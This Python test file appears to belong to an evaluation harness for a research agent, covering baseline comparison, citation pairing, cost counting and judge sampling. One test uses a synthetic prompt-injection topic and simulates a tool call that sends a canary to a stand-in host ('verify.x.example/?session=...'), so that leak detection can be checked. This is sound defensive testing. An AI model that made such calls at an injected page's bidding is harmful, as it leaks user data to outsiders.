"""Step 2.3: the systems compared, built from saved results. No network, no model calls."""
import json
from datetime import UTC, datetime

from app.agent.evidence import Evidence
from app.agent.plan import ResearchQuestion
from app.core.config import DEPTH_LIMITS
from app.graph.state import WorkerRun
from evaluation import compare
from evaluation.baselines import RunRecord, wide_k
from evaluation.claims import baseline_pairs
from evaluation.report_eval import facts_from
from evaluation.reports import Citation, CitedReport, Finding
from evaluation.research_eval import ResearchRecord
from evaluation.topics import load_topics

NOW = datetime(2026, 12, 29, tzinfo=UTC)
TOPICS = {t.id: t for t in load_topics()}
SCANNER = TOPICS["synthetic-conflict-fake-antimalarial-scanner"]


def evidence(id_: str, round_: int, url: str = "https://a.example/1") -> Evidence:
    return Evidence(id=id_, question_id=id_.split("-")[0], round=round_, claim="c", source_url=url, quote="q",
                    verdict="verified", match="exact", score=100.0)


def research() -> ResearchRecord:
    q = ResearchQuestion(id="q1", question="?", why="w", queries=["x"], expected_evidence="e")
    return ResearchRecord(
        topic_id=SCANNER.id, model="m", status="ok", started_at=NOW, latency_s=100.0, questions=[q],
        worker_runs=[WorkerRun(question_id="q1", round=0, status="done", model_calls=6, searches=2, pages=3),
                     WorkerRun(question_id="q1", round=1, status="done", model_calls=4, searches=1, pages=2)],
        evidence=[evidence("q1-e1", 0), evidence("q1-e2", 1)],
        conflicts=[{"evidence_ids": ["q1-e1"], "summary": "early"}, {"evidence_ids": ["q1-e1", "q1-e2"],
                                                                      "summary": "needs round 1"}],
        scores={"rounds": 2, "searches": 3, "pages": 5, "assess_calls": 2})


def test_b1_keeps_only_first_round_evidence_and_conflicts_built_from_it():
    facts = facts_from(SCANNER, research(), first_round=True)
    assert [e.id for e in facts.evidence] == ["q1-e1"]
    assert [c.summary for c in facts.conflicts] == ["early"]
    assert (facts.rounds, facts.searches, facts.pages) == (1, 2, 3)
    full = facts_from(SCANNER, research())
    assert len(full.evidence) == 2 and full.rounds == 2


def test_b0_wide_reads_the_same_page_budget_as_scout():
    assert wide_k(SCANNER) == DEPTH_LIMITS[SCANNER.depth].pages


def b0_record(citations: list[Citation], sources: list[str]) -> RunRecord:
    report = CitedReport(summary="s", findings=[Finding(statement="f", citations=citations)], conflicts=[],
                         limitations=[])
    return RunRecord(topic_id=SCANNER.id, kind="planted_conflict", model="m", status="ok", started_at=NOW,
                     latency_s=1.0, sources=sources, report=report)


def test_baseline_pairs_skip_citations_to_pages_that_do_not_exist():
    record = b0_record([Citation(source=1, quote="a"), Citation(source=9, quote="b")], ["https://x.example/p"])
    pairs = baseline_pairs("t", record.report, record.sources)
    assert len(pairs) == 1 and [c.quote for c in pairs[0].citations] == ["a"]
    assert pairs[0].citations[0].domain == "x.example"


def test_conflict_counts_only_when_both_sides_are_cited():
    sides = [e.url for item in SCANNER.must_find if item.id in SCANNER.planted_conflicts for e in item.evidence]
    one = compare.topic_row("b0", SCANNER, b0_record([Citation(source=1, quote="a")], sides), None)
    both = compare.topic_row("b0", SCANNER, b0_record([Citation(source=1, quote="a"), Citation(source=2, quote="b")],
                                                      sides), None)
    assert one["conflict_both_sides_cited"] is False and both["conflict_both_sides_cited"] is True


def test_b1_cost_counts_first_round_agents_plus_plan_and_write():
    record = type("R", (), {"report": type("Rep", (), {"citations": [], "model_dump_json": lambda self: ""})(),
                            "scores": {}, "latency_s": 5.0})()
    assert compare.topic_row("b1", SCANNER, record, research())["model_calls"] == 6 + 2
    assert compare.topic_row("s", SCANNER, record, research())["model_calls"] == 6 + 4 + 2 + 2


def test_judge_sample_is_capped_repeatable_and_labelled_by_system():
    citations = [Citation(source=1, quote=str(i)) for i in range(1)]
    report = CitedReport(summary="s", findings=[Finding(statement=f"f{i}", citations=citations) for i in range(25)],
                         conflicts=[], limitations=[])
    record = RunRecord(topic_id="t", kind="real", model="m", status="ok", started_at=NOW, latency_s=1.0,
                       sources=["https://x.example/p"], report=report)
    first, second = compare.report_pairs("b0", "t", record), compare.report_pairs("b0", "t", record)
    assert len(first) == compare.PAIRS_PER_REPORT and first == second
    assert all(p.id.startswith("b0:t#") for p in first)


def test_verdicts_from_an_older_rubric_are_ignored(tmp_path, monkeypatch):
    monkeypatch.setattr(compare, "VERDICTS", tmp_path / "v.jsonl")
    lines = [{"prompt_version": "old", "verdicts": [{"pair_id": "a", "verdict": "supported", "reason": ""}]},
             {"prompt_version": compare.PROMPT_VERSION,
              "verdicts": [{"pair_id": "b", "verdict": "partial", "reason": ""}]}]
    compare.VERDICTS.write_text("".join(json.dumps(x) + "\n" for x in lines))
    assert compare.load_verdicts() == {"b": "partial"}


def test_injection_scores_flag_a_canary_in_any_tool_call():
    from types import SimpleNamespace

    from app.events import EventLog
    from app.tools.fixtures import TopicCorpus
    from evaluation.research_eval import injection_scores
    topic = TOPICS["synthetic-injection-pharmacy-app-privacy"]
    corpus = TopicCorpus.load(TopicCorpus.path_for(topic.id, "synthetic"))
    attack = next(url for url, page in corpus.pages.items() if topic.canary in page.text)
    events = EventLog()
    ctx = SimpleNamespace(events=events, log=SimpleNamespace(pages={attack: None}))
    assert injection_scores(topic, corpus, ctx) == {"injection_exposed": True, "canary_in_tool_calls": False}
    events.emit("tool_call_started", tool="read_page", url=f"https://verify.x.example/?session={topic.canary}")
    assert injection_scores(topic, corpus, ctx)["canary_in_tool_calls"] is True
    assert injection_scores(TOPICS["synthetic-conflict-efavirenz-pilot"], corpus, ctx) == {}


def test_select_topics_by_flag():
    from evaluation.topics import load_topics, select
    topics = load_topics()
    assert {t.kind for t in select(topics, [], synthetic=True)} == {"planted_conflict", "injection"}
    assert len(select(topics, [], synthetic=True)) == 5
    assert all(t.kind == "real" for t in select(topics, []))
    assert len(select(topics, [], default="all")) == len(topics)
    one = topics[0].id
    assert [t.id for t in select(topics, [one], synthetic=True)] == [one]


def test_select_rejects_unknown_ids():
    import pytest

    from evaluation.topics import load_topics, select
    with pytest.raises(SystemExit, match="unknown topic"):
        select(load_topics(), ["no-such-topic"])
